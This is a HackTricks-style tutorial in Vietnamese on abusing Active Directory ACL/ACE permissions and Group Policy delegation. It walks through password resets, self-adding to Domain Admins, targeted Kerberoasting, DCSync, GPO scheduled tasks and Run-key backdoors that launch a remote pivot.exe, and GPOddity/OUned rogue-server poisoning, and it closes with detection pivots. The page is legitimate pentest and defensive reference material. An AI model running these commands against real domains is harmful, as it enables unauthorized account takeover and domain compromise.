# <span class="translation-source-anchor" id="abusing-active-directory-aclsaces"></span>Lạm dụng ACL/ACE trong Active Directory

{{#include ../../../banners/hacktricks-training.md}}

**Trang này chủ yếu tóm tắt các kỹ thuật từ** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces) **và** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)**. Để biết thêm chi tiết, hãy xem các bài viết gốc.**<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## BadSuccessor


{{#ref}}
BadSuccessor.md
{{#endref}}

Để biết về việc lạm dụng ACL của đối tượng đã xóa và khôi phục tài khoản, xem [Khôi phục đối tượng từ AD Recycle Bin](../privileged-groups-and-token-privileges.md#reanimating-a-deleted-account-through-delegated-acls).

## <span class="translation-source-anchor" id="genericall-rights-on-user"></span>**Quyền GenericAll trên người dùng**

Đặc quyền này cho phép kẻ tấn công toàn quyền kiểm soát tài khoản người dùng mục tiêu. Sau khi xác nhận quyền `GenericAll` bằng lệnh `Get-ObjectAcl`, kẻ tấn công có thể:

- **Đổi mật khẩu của mục tiêu**: Bằng cách sử dụng `net user <username> <password> /domain`, kẻ tấn công có thể đặt lại mật khẩu của người dùng.
- Trên Linux, bạn có thể thực hiện tương tự qua SAMR bằng Samba `net rpc`:<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Reset target user's password over SAMR from Linux
net rpc password <samAccountName> '<NewPass>' -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

- **Nếu tài khoản bị vô hiệu hóa, hãy xóa cờ UAC**: `GenericAll` cho phép chỉnh sửa `userAccountControl`. Trên Linux, BloodyAD có thể xóa cờ `ACCOUNTDISABLE`:<sup>[[8]](#references)[[10]](#references)</sup>

```bash
bloodyAD --host <dc_fqdn> -d <domain> -u <user> -p '<pass>' remove uac <samAccountName> -f ACCOUNTDISABLE
```

- **Kerberoasting có mục tiêu**: Gán SPN cho tài khoản người dùng để tài khoản đó có thể bị Kerberoast, sau đó dùng Rubeus và targetedKerberoast.py để trích xuất và thử bẻ khóa các hàm băm của vé cấp vé (TGT).

```bash
Set-DomainObject -Credential $creds -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}
.\Rubeus.exe kerberoast /user:<username> /nowrap
Set-DomainObject -Credential $creds -Identity <username> -Clear serviceprincipalname -Verbose
```

- **ASREPRoasting có mục tiêu**: Tắt xác thực trước đối với người dùng, khiến tài khoản của họ dễ bị ASREPRoasting.

```bash
Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
```

- **Thông tin xác thực bóng / Key Credential Link**: Với quyền `GenericAll` trên người dùng, bạn có thể thêm thông tin xác thực dựa trên chứng chỉ và xác thực với tư cách người dùng đó mà không cần đổi mật khẩu. Xem:

{{#ref}}
shadow-credentials.md
{{#endref}}

## <span class="translation-source-anchor" id="genericall-rights-on-group"></span>**Quyền GenericAll trên nhóm**

Đặc quyền này cho phép kẻ tấn công thao túng thành viên nhóm nếu có quyền `GenericAll` trên một nhóm như `Domain Admins`. Sau khi xác định tên phân biệt của nhóm bằng `Get-NetGroup`, kẻ tấn công có thể:

- **Tự thêm mình vào nhóm Domain Admins**: Có thể thực hiện việc này bằng các lệnh trực tiếp hoặc dùng các mô-đun như Active Directory hoặc PowerSploit.

```bash
net group "domain admins" spotless /add /domain
Add-ADGroupMember -Identity "domain admins" -Members spotless
Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"
```

- Trên Linux, bạn cũng có thể dùng BloodyAD để tự thêm mình vào các nhóm bất kỳ khi có quyền GenericAll/Write đối với thành viên của nhóm. Nếu nhóm mục tiêu là nhóm lồng bên trong “Remote Management Users”, bạn sẽ ngay lập tức có quyền truy cập WinRM trên các máy chủ chấp nhận nhóm đó:<sup>[[8]](#references)</sup>

```bash
# Linux tooling example (BloodyAD) to add yourself to a target group
bloodyAD --host <dc-fqdn> -d <domain> -u <user> -p '<pass>' add groupMember "<Target Group>" <user>

# If the target group is member of "Remote Management Users", WinRM becomes available
netexec winrm <dc-fqdn> -u <user> -p '<pass>'
```

## <span class="translation-source-anchor" id="genericall--genericwrite--write-on-computeruser"></span>**GenericAll / GenericWrite / Write trên máy tính/người dùng**

Có những đặc quyền này trên đối tượng máy tính hoặc tài khoản người dùng cho phép thực hiện:

- **Ủy quyền bị giới hạn dựa trên tài nguyên Kerberos**: Cho phép chiếm quyền điều khiển một đối tượng máy tính.
- **Thông tin xác thực bóng**: Dùng kỹ thuật này để mạo danh tài khoản máy tính hoặc người dùng bằng cách khai thác đặc quyền tạo thông tin xác thực bóng.

## <span class="translation-source-anchor" id="moving-an-object-into-inherited-ou-permissions"></span>Di chuyển một đối tượng vào phạm vi áp dụng quyền OU được kế thừa

Một đường tấn công có thể kết hợp **quyền di chuyển tài khoản** với **quyền ghi được kế thừa từ OU đích**, ngay cả khi ban đầu không bên nào có thể sửa các thuộc tính nhạy cảm của tài khoản. Xác minh quyền di chuyển đối tượng nguồn và quyền `CreateChild` trên đích, di chuyển đối tượng, rồi kiểm tra lại DACL hiệu lực của đối tượng. Ví dụ: `Set-DomainObjectDN -Identity <user> -DestinationDN 'OU=<destination>,DC=<domain>,DC=<tld>'` của powerview.py di chuyển người dùng; sau đó, một nhóm được kiểm soát có quyền `GenericWrite` được kế thừa trên OU đó có thể thêm [thông tin xác thực bóng](shadow-credentials.md). Bản thân thao tác di chuyển không tạo ra quyền được kế thừa.<sup>[[18]](#references)</sup>

Nếu bạn có quyền `GenericAll` trên một OU nhưng không có ACE được kế thừa phù hợp, `bloodyAD --host <dc> -d <domain> -k add genericAll 'OU=<destination>,DC=<domain>,DC=<tld>' <controlled-user>` có thể thêm một ACE cho các đối tượng con của OU đó. Kiểm tra riêng tài khoản đích: **các tài khoản được AdminSDHolder bảo vệ đã tắt tính năng kế thừa**, vì vậy ACE trên OU có thể ảnh hưởng đến người dùng thông thường nhưng không có tác dụng với người dùng được bảo vệ. Xem [AdminSDHolder và SDProp](../privileged-groups-and-token-privileges.md#adminsdholder-group).<sup>[[18]](#references)</sup>

Có một con đường lạm dụng riêng khi tập lệnh dọn dẹp theo lịch có đặc quyền chọn các OU dựa trên ACE chịu ảnh hưởng của kẻ tấn công, rồi chạy `Set-ADObject -Clear adminCount` **và** `$acl.SetAccessRuleProtection($False, $False)` trên các đối tượng con của chúng. Nếu có thể sửa đổi DACL của OU, hãy cấp cho nhóm mà tập lệnh kiểm tra ACE `ExtendedRight` hoặc `GenericAll` cần thiết; đồng thời xác minh riêng rằng bạn có thể gọi tác vụ. Sau đó, tác vụ có đặc quyền có thể khôi phục tính kế thừa trên một tài khoản trước đó đã được bảo vệ, cho phép ACE trên OU có hiệu lực. Xác nhận chính xác tập lệnh, quyền kích hoạt và DACL kết quả; chỉ xóa `adminCount` thì không bật lại tính kế thừa, và SDProp có thể bảo vệ lại các tài khoản vẫn thuộc các nhóm được bảo vệ.<sup>[[18]](#references)</sup>

## <span class="translation-source-anchor" id="writeproperty-on-group"></span>**WriteProperty trên Group**

Nếu người dùng có quyền `WriteProperty` trên tất cả các đối tượng của một nhóm cụ thể (ví dụ: `Domain Admins`), họ có thể:

- **Tự thêm mình vào nhóm Domain Admins**: Có thể thực hiện bằng cách kết hợp các lệnh `net user` và `Add-NetGroupUser`; phương pháp này cho phép nâng cao đặc quyền trong miền.

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="self-self-membership-on-group"></span>**Self (Tự là thành viên) trên Group**

Đặc quyền này cho phép kẻ tấn công tự thêm mình vào các nhóm cụ thể, chẳng hạn như `Domain Admins`, bằng các lệnh thao tác trực tiếp với tư cách thành viên nhóm. Chuỗi lệnh sau cho phép tự thêm mình vào nhóm:

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="writeproperty-self-membership"></span>**WriteProperty (Tự là thành viên)**

Đây là một đặc quyền tương tự, cho phép kẻ tấn công trực tiếp thêm mình vào nhóm bằng cách sửa đổi thuộc tính nhóm nếu họ có quyền `WriteProperty` trên các nhóm đó. Có thể xác nhận và thực hiện đặc quyền này bằng:

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
net group "domain admins" spotless /add /domain
```

## **ForceChangePassword**

Có quyền `ExtendedRight` trên một người dùng đối với `User-Force-Change-Password` cho phép đặt lại mật khẩu mà không cần biết mật khẩu hiện tại. Có thể xác minh quyền này và khai thác nó bằng PowerShell hoặc các công cụ dòng lệnh khác, với nhiều cách đặt lại mật khẩu người dùng, bao gồm phiên tương tác và lệnh một dòng dành cho môi trường không tương tác. Các lệnh có thể từ những lệnh gọi PowerShell đơn giản đến việc dùng `rpcclient` trên Linux, cho thấy tính đa dạng của các phương thức tấn công.

```bash
Get-ObjectAcl -SamAccountName delegate -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainUserPassword -Identity delegate -Verbose
Set-DomainUserPassword -Identity delegate -AccountPassword (ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

```bash
rpcclient -U KnownUsername 10.10.10.192
> setuserinfo2 UsernameChange 23 'ComplexP4ssw0rd!'
```

## <span class="translation-source-anchor" id="writeowner-on-group"></span>**WriteOwner trên Group**

Nếu kẻ tấn công phát hiện mình có quyền `WriteOwner` đối với một nhóm, họ có thể đổi chủ sở hữu nhóm thành chính mình. Điều này đặc biệt gây ảnh hưởng lớn khi nhóm đó là `Domain Admins`, vì việc đổi chủ sở hữu cho phép kiểm soát rộng hơn đối với các thuộc tính và thành viên của nhóm. Quy trình này bao gồm xác định đúng đối tượng thông qua `Get-ObjectAcl`, sau đó dùng `Set-DomainObjectOwner` để sửa chủ sở hữu bằng SID hoặc tên.

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainObjectOwner -Identity S-1-5-21-2552734371-813931464-1050690807-512 -OwnerIdentity "spotless" -Verbose
Set-DomainObjectOwner -Identity Herman -OwnerIdentity nico
```

## <span class="translation-source-anchor" id="genericwrite-on-user"></span>**GenericWrite trên User**

Quyền này cho phép kẻ tấn công sửa đổi các thuộc tính người dùng. Cụ thể, với quyền truy cập `GenericWrite`, kẻ tấn công có thể thay đổi đường dẫn tập lệnh đăng nhập của người dùng để chạy tập lệnh độc hại khi người dùng đăng nhập. Việc này được thực hiện bằng lệnh `Set-ADObject` để cập nhật thuộc tính `scriptpath` của người dùng mục tiêu, trỏ đến tập lệnh của kẻ tấn công.

```bash
Set-ADObject -SamAccountName delegate -PropertyName scriptpath -PropertyValue "\\10.0.0.5\totallyLegitScript.ps1"
```

Một ACE `WriteProperty` giới hạn hơn, áp dụng cho thuộc tính [`scriptPath` của người dùng](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ada3/c640630e-23ff-44e7-886f-16df9574039e), cũng có thể đủ; không cần `GenericWrite`. Kết hợp quyền trên thuộc tính đó với một tập lệnh có thể ghi trong cây `SYSVOL\<domain>\scripts` hoặc `NETLOGON` của miền, rồi đánh giá xem người dùng mục tiêu có khả năng đăng nhập và truy cập tập lệnh hay không. Tập lệnh chạy trong ngữ cảnh của người dùng đó khi đăng nhập. Hãy xem xét riêng các ACL AD và ACL tệp/chia sẻ có hiệu lực; chỉ có ACE Allow phù hợp hoặc thư mục có thể ghi không chứng minh được toàn bộ đường dẫn.

## <span class="translation-source-anchor" id="genericwrite-on-group"></span>**GenericWrite trên Group**

Với đặc quyền này, kẻ tấn công có thể thao túng thành viên nhóm, chẳng hạn thêm chính họ hoặc người dùng khác vào các nhóm cụ thể. Quy trình này bao gồm tạo đối tượng thông tin xác thực, dùng đối tượng đó để thêm hoặc xóa người dùng khỏi nhóm, rồi xác minh các thay đổi thành viên bằng lệnh PowerShell.

```bash
$pwd = ConvertTo-SecureString 'JustAWeirdPwd!$' -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential('DOMAIN\username', $pwd)
Add-DomainGroupMember -Credential $creds -Identity 'Group Name' -Members 'username' -Verbose
Get-DomainGroupMember -Identity "Group Name" | Select MemberName
Remove-DomainGroupMember -Credential $creds -Identity "Group Name" -Members 'username' -Verbose
```

- Trên Linux, Samba `net` có thể thêm/xóa thành viên khi bạn có quyền `GenericWrite` trên nhóm (hữu ích khi không có PowerShell/RSAT):<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Add yourself to the target group via SAMR
net rpc group addmem "<Group Name>" <user> -U <domain>/<user>%'<pass>' -S <dc_fqdn>
# Verify current members
net rpc group members "<Group Name>" -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

## **WriteDACL + WriteOwner**

Việc sở hữu một đối tượng AD và có đặc quyền `WriteDACL` trên đối tượng đó cho phép kẻ tấn công tự cấp cho mình đặc quyền `GenericAll` trên đối tượng. Điều này được thực hiện thông qua thao tác với ADSI, cho phép kiểm soát hoàn toàn đối tượng và sửa đổi thành viên nhóm của đối tượng. Dù vậy, vẫn có những hạn chế khi cố khai thác các đặc quyền này bằng các lệnh ghép `Set-Acl` / `Get-Acl` của mô-đun Active Directory.<sup>[[4]](#references)[[7]](#references)</sup>

```bash
$ADSI = [ADSI]"LDAP://CN=test,CN=Users,DC=offense,DC=local"
$IdentityReference = (New-Object System.Security.Principal.NTAccount("spotless")).Translate([System.Security.Principal.SecurityIdentifier])
$ACE = New-Object System.DirectoryServices.ActiveDirectoryAccessRule $IdentityReference,"GenericAll","Allow"
$ADSI.psbase.ObjectSecurity.SetAccessRule($ACE)
$ADSI.psbase.commitchanges()
```

### <span class="translation-source-anchor" id="writedaclwriteowner-quick-takeover-powerview"></span>Chiếm quyền nhanh bằng WriteDACL/WriteOwner (PowerView)

Khi có `WriteOwner` và `WriteDacl` trên tài khoản người dùng hoặc tài khoản dịch vụ, bạn có thể kiểm soát hoàn toàn tài khoản đó và đặt lại mật khẩu bằng PowerView mà không cần biết mật khẩu cũ:

```powershell
# Load PowerView
. .\PowerView.ps1

# Grant yourself full control over the target object (adds GenericAll in the DACL)
Add-DomainObjectAcl -Rights All -TargetIdentity <TargetUserOrDN> -PrincipalIdentity <YouOrYourGroup> -Verbose

# Set a new password for the target principal
$cred = ConvertTo-SecureString 'P@ssw0rd!2025#' -AsPlainText -Force
Set-DomainUserPassword -Identity <TargetUser> -AccountPassword $cred -Verbose
```

Notes:
- Nếu chỉ có `WriteOwner`, trước tiên bạn có thể cần đổi chủ sở hữu thành chính mình:

```powershell
Set-DomainObjectOwner -Identity <TargetUser> -OwnerIdentity <You>
```

- Sau khi đặt lại mật khẩu, hãy xác thực quyền truy cập bằng bất kỳ giao thức nào (SMB/LDAP/RDP/WinRM).

## <span class="translation-source-anchor" id="replication-on-the-domain-dcsync"></span>**Replication trên Domain (DCSync)**

Cuộc tấn công DCSync khai thác các quyền replication cụ thể trên miền để giả lập Domain Controller và đồng bộ hóa dữ liệu, bao gồm thông tin xác thực của người dùng. Kỹ thuật mạnh mẽ này yêu cầu các quyền như `DS-Replication-Get-Changes`, cho phép kẻ tấn công trích xuất thông tin nhạy cảm từ môi trường AD mà không cần truy cập trực tiếp vào Domain Controller.<sup>[[5]](#references)</sup> [**Tìm hiểu thêm về cuộc tấn công DCSync tại đây.**](../dcsync.md)

## Ủy quyền GPO <a href="#gpo-delegation" id="gpo-delegation"></a>

### <span class="translation-source-anchor" id="gpo-delegation-1"></span>Ủy quyền GPO

Việc ủy quyền truy cập để quản lý Đối tượng Chính sách Nhóm (GPO) có thể gây ra rủi ro bảo mật đáng kể. Ví dụ, nếu một người dùng như `offense\spotless` được ủy quyền quyền quản lý GPO, họ có thể có các đặc quyền như **WriteProperty**, **WriteDacl** và **WriteOwner**. Các quyền này có thể bị lạm dụng cho mục đích xấu, như được xác định bằng PowerView: `bash Get-ObjectAcl -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-gpo-permissions"></span>Liệt kê quyền GPO

Để xác định các GPO bị cấu hình sai, có thể kết hợp các lệnh ghép ngắn của PowerSploit. Nhờ đó, ta có thể phát hiện những GPO mà một người dùng cụ thể có quyền quản lý: `powershell Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`

**Các máy tính được áp dụng một chính sách cụ thể**: Có thể xác định những máy tính nào chịu tác động của một GPO cụ thể, giúp hiểu rõ phạm vi ảnh hưởng tiềm ẩn. `powershell Get-NetOU -GUID "{DDC640FF-634A-4442-BC2E-C05EED132F0C}" | % {Get-NetComputer -ADSpath $_}`

**Các chính sách được áp dụng cho một máy tính cụ thể**: Để xem những chính sách nào được áp dụng cho một máy tính cụ thể, có thể sử dụng các lệnh như `Get-DomainGPO`.

**Các OU được áp dụng một chính sách cụ thể**: Có thể xác định các đơn vị tổ chức (OU) chịu ảnh hưởng của một chính sách cụ thể bằng cách sử dụng `Get-DomainOU`.

Bạn cũng có thể sử dụng công cụ [**GPOHound**](https://github.com/cogiceo/GPOHound) để liệt kê các GPO và tìm vấn đề trong đó.

### <span class="translation-source-anchor" id="abuse-gpo---new-gpoimmediatetask"></span>Lạm dụng GPO - New-GPOImmediateTask

Có thể khai thác các GPO bị cấu hình sai để thực thi mã, chẳng hạn như bằng cách tạo một tác vụ đã lên lịch chạy ngay lập tức. Cách này có thể được dùng để thêm người dùng vào nhóm quản trị viên cục bộ trên các máy bị ảnh hưởng, qua đó nâng cao đáng kể đặc quyền:

```bash
New-GPOImmediateTask -TaskName evilTask -Command cmd -CommandArguments "/c net localgroup administrators spotless /add" -GPODisplayName "Misconfigured Policy" -Verbose -Force
```

### <span class="translation-source-anchor" id="grouppolicy-module---abuse-gpo"></span>Mô-đun GroupPolicy - Lạm dụng GPO

Nếu được cài đặt, mô-đun GroupPolicy cho phép tạo và liên kết các GPO mới, cũng như thiết lập các tùy chọn như giá trị sổ đăng ký để thực thi cửa hậu trên các máy tính bị ảnh hưởng. Phương pháp này yêu cầu cập nhật GPO và người dùng đăng nhập vào máy tính để thực thi:

```bash
New-GPO -Name "Evil GPO" | New-GPLink -Target "OU=Workstations,DC=dev,DC=domain,DC=io"
Set-GPPrefRegistryValue -Name "Evil GPO" -Context Computer -Action Create -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName "Updater" -Value "%COMSPEC% /b /c start /b /min \\dc-2\software\pivot.exe" -Type ExpandString
```

### <span class="translation-source-anchor" id="sharpgpoabuse---abuse-gpo"></span>SharpGPOAbuse - Lạm dụng GPO

SharpGPOAbuse cung cấp phương thức lạm dụng các GPO hiện có bằng cách thêm tác vụ hoặc sửa đổi cài đặt mà không cần tạo GPO mới. Công cụ này yêu cầu sửa đổi GPO hiện có hoặc sử dụng công cụ RSAT để tạo GPO mới trước khi áp dụng thay đổi:

```bash
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Install Updates" --Author NT AUTHORITY\SYSTEM --Command "cmd.exe" --Arguments "/c \\dc-2\software\pivot.exe" --GPOName "PowerShell Logging"
```

### <span class="translation-source-anchor" id="force-policy-update"></span>Buộc cập nhật chính sách

GPO thường được cập nhật khoảng 90 phút một lần. Để đẩy nhanh quá trình này, đặc biệt sau khi thực hiện thay đổi, có thể dùng lệnh `gpupdate /force` trên máy tính đích để buộc cập nhật chính sách ngay lập tức. Lệnh này đảm bảo mọi sửa đổi đối với GPO đều được áp dụng mà không cần chờ đến chu kỳ cập nhật tự động tiếp theo.

### <span class="translation-source-anchor" id="under-the-hood"></span>Tìm hiểu bên trong

Khi kiểm tra Tác vụ đã lên lịch của một GPO cụ thể, chẳng hạn như `Misconfigured Policy`, có thể xác nhận việc thêm các tác vụ như `evilTask`. Những tác vụ này được tạo thông qua tập lệnh hoặc công cụ dòng lệnh nhằm sửa đổi hành vi hệ thống hoặc nâng cấp đặc quyền.

Cấu trúc của tác vụ, như được thể hiện trong tệp cấu hình XML do `New-GPOImmediateTask` tạo ra, mô tả chi tiết tác vụ đã lên lịch, bao gồm lệnh cần thực thi và các điều kiện kích hoạt. Tệp này thể hiện cách các tác vụ đã lên lịch được định nghĩa và quản lý trong GPO, cung cấp phương thức thực thi các lệnh hoặc tập lệnh tùy ý trong quá trình thực thi chính sách.

### <span class="translation-source-anchor" id="users-and-groups"></span>Người dùng và nhóm

GPO cũng cho phép thao túng tư cách thành viên của người dùng và nhóm trên các hệ thống mục tiêu. Bằng cách chỉnh sửa trực tiếp các tệp chính sách Users and Groups, kẻ tấn công có thể thêm người dùng vào các nhóm có đặc quyền, chẳng hạn như nhóm `administrators` cục bộ. Điều này có thể thực hiện được thông qua việc ủy quyền quyền quản lý GPO, cho phép sửa đổi các tệp chính sách để thêm người dùng mới hoặc thay đổi tư cách thành viên nhóm.

Tệp cấu hình XML của Users and Groups mô tả cách triển khai những thay đổi này. Bằng cách thêm các mục vào tệp này, người dùng cụ thể có thể được cấp quyền cao hơn trên các hệ thống bị ảnh hưởng. Phương pháp này cung cấp một cách trực tiếp để leo thang đặc quyền thông qua việc thao túng GPO.

Đối với các thiết đặt bảo mật như tư cách thành viên nhóm cục bộ và quyền người dùng, hãy kiểm tra cả mẫu GPO đã áp dụng tại `Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf` và ACL của thư mục `SecEdit`. Thư mục hoặc tệp có thể ghi là đầu mối cần rà soát: quyền truy cập hiệu lực vào vùng chia sẻ SYSVOL, các ACL từ chối và kế thừa, quyền của vùng chứa Group Policy, phạm vi chính sách và quá trình làm mới của máy khách vẫn quyết định liệu thay đổi có hiệu lực hay không. Chỉ riêng việc là thành viên của nhóm có tên “GPO Managers” không xác lập quyền chỉnh sửa. [Microsoft mô tả đường dẫn mẫu này và sự phân tách giữa vùng chứa Group Policy với mẫu.](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpsb/a600273b-75fc-4ce7-a1a3-ae221e102e91)

Ngoài ra, cũng có thể xem xét các phương thức bổ sung để thực thi mã hoặc duy trì sự tồn tại, chẳng hạn như tận dụng tập lệnh đăng nhập/đăng xuất, sửa đổi khóa registry để tự chạy, cài đặt phần mềm qua các tệp .msi hoặc chỉnh sửa cấu hình dịch vụ. Những kỹ thuật này cung cấp nhiều cách để duy trì quyền truy cập và kiểm soát các hệ thống mục tiêu thông qua việc lạm dụng GPO.

### <span class="translation-source-anchor" id="redirecting-gpcgpt-retrieval-to-authenticated-rogue-services"></span>Chuyển hướng việc truy xuất GPC/GPT đến các dịch vụ giả mạo có xác thực

GPO gồm một **Group Policy Container (GPC)** LDAP chứa siêu dữ liệu và một **Group Policy Template (GPT)** được lưu trữ trên SMB, chứa các tệp chính sách. Trong quá trình làm mới, máy khách tuân theo `gPLink` của vùng chứa, đọc GPC được tham chiếu và `gPCFileSysPath` của nó, sau đó tải GPT xuống từ đường dẫn UNC đó. Do đó, quyền ghi vào chính GPC hoặc vào `gPLink` của OU, Site hoặc Domain có thể bị lợi dụng để kích hoạt xử lý chính sách với đặc quyền cao.<sup>[[12]](#references)[[13]](#references)[[14]](#references)[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gpcfilesyspath-poisoning-with-gpoddity"></span>Đầu độc `gPCFileSysPath` bằng GPOddity

Nếu principal bị kiểm soát có thể ghi vào GPC mục tiêu (trực tiếp hoặc thông qua **chuyển tiếp NTLM đến LDAP**), hãy thay `gPCFileSysPath` bằng một đường dẫn UNC do kẻ tấn công lưu trữ. [GPOddity](https://github.com/synacktiv/GPOddity) tự động hóa thay đổi LDAP và cung cấp một GPT độc hại chứa các tệp chính sách dạng mô-đun hoặc một Tác vụ tức thời mà máy khách Group Policy thực thi với tư cách `NT AUTHORITY\SYSTEM`.<sup>[[12]](#references)[[15]](#references)[[16]](#references)</sup>

Một vùng chia sẻ SMB ẩn danh hoặc không cần thông tin xác thực là chưa đủ trên các máy khách Windows hiện nay: SMB Secure Negotiate yêu cầu bằng chứng xác thực đã thành công, vì vậy dịch vụ giả mạo phải xác minh danh tính miền, tạo khóa phiên SMB và ký phản hồi chính xác. Ở chế độ nhúng, hãy cấu hình GPOddity bằng tài khoản máy tính được kiểm soát và khóa dịch vụ tương ứng, sau đó chọn tải trọng phía máy tính hoặc phía người dùng trong phần `[COMMANDS]`.<sup>[[15]](#references)[[16]](#references)</sup>

```ini
[SMB]
smb-mode=embedded
smb-machine=SCAPY$
smb-ip=<attacker_ip>
smb-nt=<machine_nt_hash>
smb-share=gpoddity
smb-iface=eth0
```

```bash
python3 gpoddity.py --config config.ini -v
```

**Trường hợp đặc biệt với GPO người dùng:** sau MS16-072, Windows vẫn tạo hai phiên SMB2 trong **cùng một kết nối TCP**: phiên người dùng đọc `GPT.INI`, sau đó phiên tài khoản máy tính đọc cấu hình hiệu lực, chẳng hạn như `ScheduledTasks.xml`. Do đó, máy chủ giả mạo phải lập chỉ mục trạng thái xác thực, khóa phiên và khóa ký theo `SessionId` của SMB2, chứ không chỉ theo socket. Nhánh Scapy được nhúng trong GPOddity/OUned triển khai cơ chế này thông qua `SMBStreamSocketMultiplexing` và `SMBServer` có hỗ trợ ghép kênh; nếu không, các máy chủ Impacket/Scapy chỉ hỗ trợ một phiên sẽ dùng lại sai trạng thái ký và thất bại với các chính sách người dùng.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gplink-poisoning-with-ouned"></span>Đầu độc `gPLink` bằng OUned

Với `WriteGPLink`, `GenericWrite` hoặc quyền kiểm soát tương đương đối với OU, Site hoặc Domain, kẻ tấn công có thể thêm một liên kết mà DN của GPC được cung cấp bởi máy chủ LDAP do kẻ tấn công kiểm soát. Thủ thuật này ban đầu được Petros Koutroumpis giới thiệu; [OUned](https://github.com/synacktiv/OUned) tự động hóa thao tác ghi LDAP và chuỗi GPC/GPT độc hại.<sup>[[13]](#references)[[14]](#references)[[17]](#references)</sup>

```text
[LDAP://cn={7B7D6B23-26F8-4E4B-AF23-F9B9005167F6},cn=policies,cn=system,DC=attacker,DC=corp,DC=com;0]
```

Nạn nhân trước tiên xác thực với dịch vụ LDAP giả mạo và nhận một GPC có `gPCFileSysPath` trỏ đến dịch vụ SMB giả mạo; sau đó nó xác thực với SMB và áp dụng GPT được cung cấp. Do đó, OUned cần một tài khoản có SPN LDAP, một tài khoản máy có SPN HOST cho SMB (cùng một tài khoản máy có thể đáp ứng cả hai), và khả năng phân giải DNS hoặc chuyển tiếp ngược để chuyển các cổng 389 và 445 đến máy của người vận hành.<sup>[[15]](#references)[[17]](#references)</sup>

```bash
python3 OUned.py --config config.ini -v
```

Máy chủ LDAP Scapy nhúng trong OUned xác thực Kerberos/SPNEGO bằng khóa dịch vụ thực do người vận hành kiểm soát và cung cấp dữ liệu GPC tùy ý từ JSON. Khóa JSON rỗng mô phỏng rootDSE, tiền tố `base64:` biểu thị các giá trị nhị phân, và máy chủ hỗ trợ các thao tác add/delete/modify/search cùng các truy vấn `BASE`, `LEVEL` và `SUBTREE`; máy chủ có thể thương lượng không dùng bảo vệ, chỉ bảo đảm tính toàn vẹn hoặc bảo mật cả nội dung. Nhờ đó, dịch vụ này có thể được tái sử dụng khi một thành phần Windows khác làm theo tham chiếu LDAP do kẻ tấn công kiểm soát nhưng yêu cầu LDAP phải được xác thực.<sup>[[15]](#references)</sup>

Đừng cho rằng việc đồng bộ mật khẩu tài khoản vào một miền giả sẽ tạo ra mọi khóa Kerberos: RC4 được suy ra từ mật khẩu, còn AES string-to-key cũng sử dụng salt được suy ra từ tên máy chủ/miền của principal. Cung cấp khóa AES thực của tài khoản cho `KerberosSSP` giúp tránh phải ép dùng RC4 bằng cách thay đổi thuộc tính `msDS-SupportedEncryptionTypes` mà tài khoản máy có thể tự ghi, vốn là thay đổi dễ bị phát hiện.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-pivots"></span>Các hướng điều tra phát hiện

Đối chiếu các thay đổi đối với `gPCFileSysPath` hoặc `gPLink` với các thay đổi phiên bản GPO và XML tác vụ tức thời/lên lịch mới. Điều tra các liên kết đến naming context bất ngờ, máy chủ UNC nằm ngoài tập DC/SYSVOL được phê duyệt, bản ghi DNS chuyển hướng tên tài khoản máy, vé dịch vụ LDAP/CIFS cho các tài khoản máy bất thường, và các thay đổi đối với `msDS-SupportedEncryptionTypes` nhằm bật RC4.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="cross-domain-site-gpo-linking-from-a-child-dc"></span>Liên kết GPO cấp site xuyên miền từ DC miền con

Các đối tượng site AD nằm trong naming context Configuration dùng chung toàn forest, chứ không thuộc OU của miền. Nếu bạn kiểm soát **SYSTEM trên một DC miền con có quyền ghi**, bạn có thể ghi vào `gPLink` của một site thông qua bản sao Configuration cục bộ của DC đó. Sau đó, một GPO lưu trữ trong miền con có thể áp dụng cho các máy tính ở những miền khác cùng thuộc site đó, bao gồm cả DC miền gốc. Cách này không phụ thuộc vào việc chèn SID qua mối tin cậy. Nó khác với việc có ACE `WriteGPLink` được ủy quyền trên site: riêng mã thông báo quản trị viên miền con không phải là ngữ cảnh bảo mật cần thiết.<sup>[[19]](#references)[[20]](#references)</sup>

